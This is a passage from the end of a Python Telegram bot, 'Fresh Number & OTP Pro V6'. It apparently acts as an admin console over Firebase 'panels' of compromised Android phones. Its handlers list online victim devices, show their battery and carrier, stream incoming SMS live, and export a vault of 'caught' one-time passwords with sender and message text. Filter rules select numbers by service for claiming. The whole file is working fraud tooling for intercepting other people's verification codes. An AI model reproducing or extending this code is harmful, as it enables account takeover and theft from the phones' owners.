        f"🏢 Sender: <code>{html.escape(sender_val)}</code> | 💬 Msg: <code>{html.escape(msg_val)}</code>",
        parse_mode="HTML",
        reply_markup=kb
    )


@bot.callback_query_handler(func=lambda call: True)
def handle_callback(call):
    try:
        _dispatch_callback(call)
    except Exception as e:
        logger.exception(f"Callback handler error: {e}")
        safe_answer_callback(call, "⚠️ Error handled, please retry.")


def _dispatch_callback(call):
    if not check_admin_access(call):
        return
    global CURRENT_CHAT_ID
    user_id = call.from_user.id
    chat_id = call.message.chat.id
    msg_id = call.message.message_id
    data = call.data or ""
    CURRENT_CHAT_ID = chat_id

    if data == "noop":
        safe_answer_callback(call)
        return

    if data == "main_menu":
        safe_answer_callback(call, "🔄 Refreshed")
        pop_state(user_id)
        send_dashboard(chat_id, msg_id)
        return

    if data == "extract_fresh":
        safe_answer_callback(call, "⚡ Extracting...")
        dispense_fresh_number(chat_id)
        return

    if data == "extract_batch_5":
        safe_answer_callback(call, "📦 Preparing Batch 5...")
        dispense_batch_numbers(chat_id, 5)
        return

    if data.startswith("rpage:"):
        pg = int(data.split(":", 1)[1])
        safe_answer_callback(call, f"Page {pg+1}")
        send_rank_browser(chat_id, pg, msg_id)
        return

    if data == "export_live_txt":
        with DATA_LOCK:
            nums = [d["phone"] for d in RANKED_DEVICES if d.get("phone")]
        if not nums:
            safe_answer_callback(call, "⚠️ No live numbers to export!")
            return
        safe_answer_callback(call, f"📥 Exporting {len(nums)} live numbers...")
        bio = io.BytesIO("\n".join(nums).encode("utf-8"))
        bio.name = f"live_online_numbers_{len(nums)}.txt"
        bot.send_document(chat_id, bio, caption=f"🟢 <b>{len(nums)} Live Online Filtered Numbers (IST Ranked)</b>", parse_mode="HTML")
        return

    if data == "export_otps_txt":
        with DATA_LOCK:
            vault = list(OTP_VAULT)
        if not vault:
            safe_answer_callback(call, "⚠️ OTP Vault empty!")
            return
        safe_answer_callback(call, f"📥 Exporting {len(vault)} OTPs...")
        lines = [f"{v['ts_ist']} | {v['phone']} | {v['sender']} | {v['otp']} | {v['body']}" for v in vault]
        bio = io.BytesIO("\n".join(lines).encode("utf-8"))
        bio.name = f"otp_vault_{len(vault)}.txt"
        bot.send_document(chat_id, bio, caption=f"🔑 <b>{len(vault)} Caught Live OTPs</b>", parse_mode="HTML")
        return

    if data == "live_radar":
        safe_answer_callback(call, "🔄 Radar Updated")
        send_live_radar_message(chat_id, msg_id)
        return

    if data == "rescan_now":
        safe_answer_callback(call, "🔄 Starting online scan...")
        _trigger_interactive_rescan(chat_id)
        return

    # ── Filters & Quick Service Radar Filters ──
    if data == "filter_menu":
        safe_answer_callback(call)
        pop_state(user_id)
        send_filter_menu_message(chat_id, msg_id)
        return

    if data.startswith("qflt:"):
        _, mode, svc = data.split(":", 2)
        new_rule = {
            "id": f"r{int(time.time() * 1000) % 1000000}",
            "name": f"{svc} ({'EX' if mode == 'exclude' else 'ONLY'})"[:26],
            "sender": svc,
            "msg": "*",
            "mode": mode,
            "is_regex": False,
            "enabled": True,
        }
        with DATA_LOCK:
            STORE.setdefault("custom_filters", []).append(new_rule)
        save_store()
        rebuild_filtered_pools_from_cache()
        safe_answer_callback(call, f"✅ Added {mode.upper()} {svc}! ({STATS['total_live_numbers']} Live)", show_alert=True)
        send_filter_menu_message(chat_id, msg_id)
        return

    if data == "toggle_bigbon":
        STORE["bigbon_filter"] = not STORE.get("bigbon_filter", False)
        save_store()
        rebuild_filtered_pools_from_cache()
        safe_answer_callback(call, f"Bigbon: {'ON' if STORE['bigbon_filter'] else 'OFF'} ({STATS['total_live_numbers']} Live)")
        send_filter_menu_message(chat_id, msg_id)
        return

    if data == "add_filter_wizard":
        safe_answer_callback(call)
        set_state(user_id, step="filter_sender")
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⏭ Any Sender (*)", "filter_any_sender", "primary"), ib("❌ Cancel", "filter_menu", "danger"))
        safe_send_message(
            chat_id,
            "🏢 <b>Step 1/3 — Sender likhein</b> (e.g. <code>BGCITY, BIGBKT</code>)\n"
            "<i>Ya 1-line shortcut bhejein: <code>SENDER | MESSAGE</code></i>",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if data == "filter_any_sender":
        safe_answer_callback(call)
        set_state(user_id, step="filter_msg", sender="*")
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⏭ Any Message (*)", "filter_any_msg", "primary"), ib("❌ Cancel", "filter_menu", "danger"))
        safe_send_message(chat_id, "💬 <b>Step 2/3 — Message Keyword likhein:</b>", parse_mode="HTML", reply_markup=kb)
        return

    if data == "filter_any_msg":
        safe_answer_callback(call)
        st = get_state(user_id)
        sender_val = st.get("sender", "*")
        set_state(user_id, step="filter_mode", sender=sender_val, msg="*")
        _ask_filter_mode(chat_id, sender_val, "*")
        return

    if data.startswith("save_rule:"):
        mode = data.split(":", 1)[1]
        st = pop_state(user_id) or {}
        sender_val = st.get("sender", "*")
        msg_val = st.get("msg", "*")
        if sender_val == "*" and msg_val == "*":
            safe_answer_callback(call, "⚠️ Both cannot be *!")
            return
        name = f"{sender_val if sender_val != '*' else 'ANY'} → {msg_val if msg_val != '*' else 'ANY'}"[:28]
        new_rule = {
            "id": f"r{int(time.time() * 1000) % 1000000}",
            "name": name,
            "sender": sender_val,
            "msg": msg_val,
            "mode": mode,
            "is_regex": False,
            "enabled": True,
        }
        with DATA_LOCK:
            STORE.setdefault("custom_filters", []).append(new_rule)
        save_store()
        rebuild_filtered_pools_from_cache()
        safe_answer_callback(call, f"✅ Rule Saved! {STATS['total_live_numbers']} Live pass")
        send_filter_menu_message(chat_id, msg_id)
        return

    if data.startswith("toggle_rule:"):
        rid = data.split(":", 1)[1]
        with DATA_LOCK:
            for r in STORE.get("custom_filters", []):
                if r.get("id") == rid:
                    r["enabled"] = not r.get("enabled", True)
                    break
        save_store()
        rebuild_filtered_pools_from_cache()
        safe_answer_callback(call, f"🔄 Toggled! {STATS['total_live_numbers']} Live pass")
        send_filter_menu_message(chat_id, msg_id)
        return

    if data.startswith("del_rule:"):
        rid = data.split(":", 1)[1]
        with DATA_LOCK:
            STORE["custom_filters"] = [r for r in STORE.get("custom_filters", []) if r.get("id") != rid]
        save_store()
        rebuild_filtered_pools_from_cache()
        safe_answer_callback(call, "🗑 Deleted!")
        send_filter_menu_message(chat_id, msg_id)
        return

    # ── Claimed, OTP Vault & Streams ──
    if data == "menu_claimed":
        safe_answer_callback(call)
        send_claimed_and_vault_menu(chat_id, msg_id, tab="claimed")
        return

    if data == "menu_otp_vault":
        safe_answer_callback(call)
        send_claimed_and_vault_menu(chat_id, msg_id, tab="vault")
        return

    if data == "refresh_claimed":
        safe_answer_callback(call, "💓 Checking vitality...")
        if ENGINE_INSTANCE and ENGINE_LOOP:
            async def _refresh():
                with DATA_LOCK:
                    items = list(CLAIMED_POOL[:10])
                async def _one(c):
                    c["vitality"] = await ENGINE_INSTANCE.check_device_vitality(c.get("panel_entry") or c["panel"], c["cid"], c.get("sms_subpath"))
                await asyncio.gather(*[_one(c) for c in items], return_exceptions=True)
            try:
                _run_async(_refresh(), timeout=20)
            except Exception:
                pass
        send_claimed_and_vault_menu(chat_id, msg_id, tab="claimed")
        return

    if data == "clear_claimed_confirm":
        with DATA_LOCK:
            CLAIMED_POOL.clear()
        conn = get_db_connection()
        if conn:
            try:
                with conn.cursor() as cur:
                    cur.execute("TRUNCATE TABLE fresh_claimed_pool;")
                conn.commit()
            except Exception:
                pass
            finally:
                conn.close()
        save_store()
        safe_answer_callback(call, "🗑 Claimed cleared!")
        send_claimed_and_vault_menu(chat_id, msg_id, tab="claimed")
        return

    if data.startswith("manage:"):
        tid = data.split(":", 1)[1]
        target = TARGET_REGISTRY.get(tid)
        if not target:
            safe_answer_callback(call, "⚠️ Expired")
            return
        safe_answer_callback(call)
        v = target.get("vitality", {"badge": "🟢 Online", "battery": "N/A", "model": "Android", "carrier": "N/A"})
        if ENGINE_INSTANCE and ENGINE_LOOP:
            try:
                v = _run_async(ENGINE_INSTANCE.check_device_vitality(target.get("panel_entry") or target["panel"], target["cid"], target.get("sms_subpath")), timeout=10)
                target["vitality"] = v
            except Exception:
                pass
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⚡ Stream Live OTP", f"stream:{tid}", "success"), ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"))
        kb.add(ib("💓 Re-Check", f"check:{tid}", "primary"), ib("📋 Back to Pool", "menu_claimed", "primary"))
        safe_edit_or_send(
            chat_id, msg_id,
            f"📱 <b>{html.escape(target['phone'])}</b>\n"
            f"💓 {html.escape(v['badge'])} | 📶 {html.escape(str(v.get('carrier', 'N/A')))} | 🔋 {html.escape(str(v.get('battery', 'N/A')))}\n"
            f"📱 {html.escape(str(v.get('model', 'Android')))} | 🌐 <code>{html.escape(target['panel'])}</code>",
            reply_markup=kb
        )
        return

    if data.startswith("check:"):
        tid = data.split(":", 1)[1]
        target = TARGET_REGISTRY.get(tid)
        if not target:
            safe_answer_callback(call, "⚠️ Expired")
            return
        v = target.get("vitality", {"badge": "N/A", "battery": "N/A"})
        if ENGINE_INSTANCE and ENGINE_LOOP:
            try:
                v = _run_async(ENGINE_INSTANCE.check_device_vitality(target.get("panel_entry") or target["panel"], target["cid"], target.get("sms_subpath")), timeout=10)
                target["vitality"] = v
            except Exception:
                pass
        safe_answer_callback(call, f"{v['badge']} | 🔋 {v.get('battery', 'N/A')}", show_alert=True)
        return

    if data.startswith("stream:"):
        tid = data.split(":", 1)[1]
        target = TARGET_REGISTRY.get(tid)
        if not target:
            safe_answer_callback(call, "⚠️ Expired")
            return
        new_tid = start_stream_for_target(target, chat_id)
        safe_answer_callback(call, f"🚀 Streaming {target['phone']}!")
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("📩 Latest 5 Msg", f"fetch:{new_tid}", "primary"), ib("⏹ Stop Stream", f"stop_one:{new_tid}", "danger"))
        safe_send_message(chat_id, f"🚀 <b>Listening Live:</b> <code>{html.escape(target['phone'])}</code>", parse_mode="HTML", reply_markup=kb)
        return

    if data.startswith("streambatch:"):
        tids_raw = data.split(":", 1)[1].split(",")
        started = 0
        for tid in tids_raw:
            t = TARGET_REGISTRY.get(tid)
            if t:
                start_stream_for_target(t, chat_id)
                started += 1
        safe_answer_callback(call, f"🔥 Started {started} simultaneous live streams!", show_alert=True)
        return

    if data.startswith("stop_one:"):
        tid = data.split(":", 1)[1]
        sinfo = ACTIVE_STREAMS.pop(tid, None)
        if sinfo and sinfo.get("task") and ENGINE_LOOP:
            ENGINE_LOOP.call_soon_threadsafe(sinfo["task"].cancel)
        safe_answer_callback(call, "⏹ Stream stopped!")
        return

    if data == "stop_all_streams":
        for sinfo in list(ACTIVE_STREAMS.values()):
            t = sinfo.get("task")
            if t and not t.done() and ENGINE_LOOP:
                ENGINE_LOOP.call_soon_threadsafe(t.cancel)
        ACTIVE_STREAMS.clear()
        safe_answer_callback(call, "⏹ All streams stopped!")
        send_live_radar_message(chat_id, msg_id)
        return

    if data.startswith("fetch:"):
        tid = data.split(":", 1)[1]
        target = TARGET_REGISTRY.get(tid)
        if not target or not ENGINE_INSTANCE or not ENGINE_LOOP:
            safe_answer_callback(call, "⚠️ Expired")
            return
        safe_answer_callback(call, "📩 Fetching...")
        try:
            report = _run_async(
                ENGINE_INSTANCE.fetch_latest_5_messages(
                    target.get("panel_entry") or target["panel"],
                    target["cid"],
                    target["phone"],
                    target.get("sms_subpath")
                ),
                timeout=15
            )
        except Exception as e:
            report = f"❌ Error: <code>{html.escape(str(e))}</code>"
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⚡ Stream Live OTP", f"stream:{tid}", "success"), ib("🔄 Next Fresh", "extract_fresh", "primary"))
        safe_send_message(chat_id, report, parse_mode="HTML", reply_markup=kb)
        return

    # ── Panels & Settings ──
    if data == "settings_menu":
        safe_answer_callback(call)
        send_panels_and_settings_hub(chat_id, msg_id)
        return

    if data == "add_panel":
        safe_answer_callback(call)
        set_state(user_id, step="add_panel")
        safe_send_message(chat_id, "📝 <b>Send Firebase URLs or .txt/.json file:</b>", parse_mode="HTML")
        return

    if data == "view_panels":
        safe_answer_callback(call)
        send_panels_list_message(chat_id, msg_id)
        return

    if data == "prune_locked_panels":
        with DATA_LOCK:
            before = len(STORE["panels"])
            STORE["panels"] = [p for p in STORE["panels"] if _parse_panel_entry(p)[0] not in LOCKED_PANELS]
            removed = before - len(STORE["panels"])
            LOCKED_PANELS.clear()
            STATS["locked_panels"] = 0
        save_store()
        _sync_panels_txt_file()
        safe_answer_callback(call, f"🧹 Removed {removed} locked panels!")
        send_panels_list_message(chat_id, msg_id)
        return

    if data == "clear_panels_prompt":
        safe_answer_callback(call)
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⚠️ Yes, Clear All", "clear_panels_action", "danger"), ib("❌ Cancel", "view_panels", "primary"))
        safe_edit_or_send(chat_id, msg_id, "⚠️ <b>Delete ALL panels?</b>", reply_markup=kb)
        return

    if data == "clear_panels_action":
        with DATA_LOCK:
            STORE["panels"] = []
            ALL_ONLINE_CACHE.clear()
            RANKED_DEVICES.clear()
            PREWARMED_QUEUE.clear()
            STATS["total_online_raw"] = 0
            STATS["total_live_numbers"] = 0
        save_store()
        _sync_panels_txt_file()
        safe_answer_callback(call, "🗑 Panels cleared!")
        send_dashboard(chat_id, msg_id)
        return

    if data == "clear_used":
        clear_used_numbers_db()
        rebuild_filtered_pools_from_cache()
        safe_answer_callback(call, f"🗑 Used cleared! {STATS['total_live_numbers']} Live ready")
        send_panels_and_settings_hub(chat_id, msg_id)
        return

    if data == "toggle_auto_stream":
        STORE["auto_stream"] = not STORE.get("auto_stream", False)
        save_store()
        safe_answer_callback(call, f"🔥 Auto-Stream: {'ON' if STORE['auto_stream'] else 'OFF'}")
        send_panels_and_settings_hub(chat_id, msg_id)
        return

    if data == "cycle_stream_timeout":
        choices = [5, 10, 15, 30, 0]
        cur = int(STORE.get("stream_timeout_min", 15))
        STORE["stream_timeout_min"] = choices[(choices.index(cur) + 1) % len(choices)] if cur in choices else 15
        save_store()
        safe_answer_callback(call, f"⏱ Expire: {STORE['stream_timeout_min']}m")
        send_panels_and_settings_hub(chat_id, msg_id)
        return

    if data == "cycle_prewarm_target":
        choices = [15, 25, 40, 60]
        cur = STORE.get("prewarm_target", 25)
        STORE["prewarm_target"] = choices[(choices.index(cur) + 1) % len(choices)] if cur in choices else 25
        save_store()
        rebuild_filtered_pools_from_cache()
        safe_answer_callback(call, f"⚡ Buffer: {STORE['prewarm_target']}")
        send_panels_and_settings_hub(chat_id, msg_id)
        return

    if data == "cycle_concurrency":
        choices = [80, 120, 160, 200]
        cur = STORE.get("concurrency", 120)
        STORE["concurrency"] = choices[(choices.index(cur) + 1) % len(choices)] if cur in choices else 120
        save_store()
        safe_answer_callback(call, f"🚀 Concurrency: {STORE['concurrency']}")
        send_panels_and_settings_hub(chat_id, msg_id)
        return

    if data == "toggle_multi_stream":
        STORE["multi_stream"] = not STORE.get("multi_stream", True)
        save_store()
        safe_answer_callback(call, f"🔀 Multi-Stream: {'ON' if STORE['multi_stream'] else 'OFF'}")
        send_panels_and_settings_hub(chat_id, msg_id)
        return

    if data == "toggle_auto_prewarm":
        STORE["auto_prewarm"] = not STORE.get("auto_prewarm", True)
        save_store()
        safe_answer_callback(call, f"🔁 Auto Scan: {'ON' if STORE['auto_prewarm'] else 'OFF'}")
        send_panels_and_settings_hub(chat_id, msg_id)
        return

    safe_answer_callback(call)


# ─── RENDER HEALTH WEB SERVER ────────────────────────────────────────────────
def start_web_server():
    import http.server
    import socketserver
    port = int(os.environ.get("PORT", 8080))

    class Handler(http.server.SimpleHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.send_header("Content-type", "text/plain")
            self.end_headers()
            self.wfile.write(b"Fresh Number & OTP Pro V6 is alive!")

        def log_message(self, format, *args):
            return

    class ReusableTCPServer(socketserver.TCPServer):
        allow_reuse_address = True

    try:
        with ReusableTCPServer(("0.0.0.0", port), Handler) as httpd:
            logger.info(f"Health server running on 0.0.0.0:{port}")
            httpd.serve_forever()
    except Exception as e:
        logger.warning(f"Health server notice on port {port}: {e}")


# ─── MAIN ENTRY ──────────────────────────────────────────────────────────────
if __name__ == "__main__":
    threading.Thread(target=start_web_server, daemon=True).start()
    init_db()
    load_store()
    start_engine_loop()

    print("🤖 Fresh Number & OTP Pro V6 start ho raha hai...")
    print(f"   Admin ID: {ADMIN_USER_ID} | Panels: {len(STORE['panels'])} | Filters: {len(STORE['custom_filters'])}")

    try:
        bot.delete_webhook(drop_pending_updates=True)
    except Exception:
        try:
            bot.remove_webhook()
        except Exception:
            pass

    target_chat = CURRENT_CHAT_ID or STORE.get("last_chat_id") or ADMIN_USER_ID
    try:
        send_dashboard(target_chat, attach_reply_kb=True)
    except Exception:
        pass

    while True:
        try:
            bot.infinity_polling(timeout=15, long_polling_timeout=10, skip_pending=True)
            break
        except ApiTelegramException as e:
            if getattr(e, "error_code", None) == 409:
                print("⚠️ Telegram 409 Conflict: waiting 15s...")
                time.sleep(15)
                continue
            elif getattr(e, "error_code", None) == 429:
                retry_after = getattr(e, "result_json", {}).get("parameters", {}).get("retry_after", 10)
                time.sleep(min(retry_after, 30))
            else:
                logger.error(f"Polling ApiTelegramException: {e}")
                time.sleep(3)
        except KeyboardInterrupt:
            save_store()
            print("\n👋 Bot stopped.")
            break
        except Exception as e:
            logger.error(f"Polling error: {e}")
            time.sleep(3)
